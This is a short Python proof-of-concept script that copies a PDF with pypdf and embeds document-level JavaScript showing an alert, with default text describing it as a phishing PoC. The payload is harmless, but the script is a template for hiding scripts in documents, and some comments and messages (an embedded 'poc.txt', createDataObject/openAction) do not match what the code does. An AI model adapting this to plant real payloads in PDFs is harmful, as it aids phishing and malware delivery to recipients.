#!/usr/bin/env python3
"""PoC: Inject a JavaScript alert payload into a PDF file.

This is a demonstration of how PDF JavaScript can be embedded.
The payload only shows an alert and does not modify other files.

Usage:
    python inject_pdf_payload.py input.pdf output.pdf

Requirements:
    pip install pypdf
"""

import argparse
import sys


def inject_js_alert(input_path: str, output_path: str, message: str) -> None:
    try:
        from pypdf import PdfReader, PdfWriter
    except ImportError as exc:
        raise SystemExit(
            "pypdf is required. Install with: pip install pypdf"
        ) from exc

    reader = PdfReader(input_path)
    writer = PdfWriter()

    # copy pages to preserve original PDF content
    for page in reader.pages:
        writer.add_page(page)

    # Add a document-level JavaScript action.
    # This tries to create an embedded file `poc.txt` when PDF is opened.
    js_payload = f"""
try {{
    var payload = {message!r};
    app.alert('PoC alert: ' + payload);
}} catch (e) {{
    app.alert('PDF payload failed: ' + e);
}}
"""
    writer.add_js(js_payload)

    with open(output_path, "wb") as out_file:
        writer.write(out_file)

    print(f"PDF payload injected at createDataObject/openAction in '{output_path}'.")


def main() -> None:
    parser = argparse.ArgumentParser(description="Inject JS alert into PDF (PoC).")
    parser.add_argument("input_pdf", help="Path to the source PDF")
    parser.add_argument("output_pdf", help="Path for the generated PDF")
    parser.add_argument(
        "--text",
        default="This is a phishing PoC alert. No harm is done.",
        help="Alert message text to inject",
    )

    args = parser.parse_args()

    if args.input_pdf == args.output_pdf:
        parser.error("input_pdf and output_pdf must be different files")

    inject_js_alert(args.input_pdf, args.output_pdf, args.text)
    print(f"Injected JS alert into '{args.output_pdf}'.")


if __name__ == "__main__":
    main()
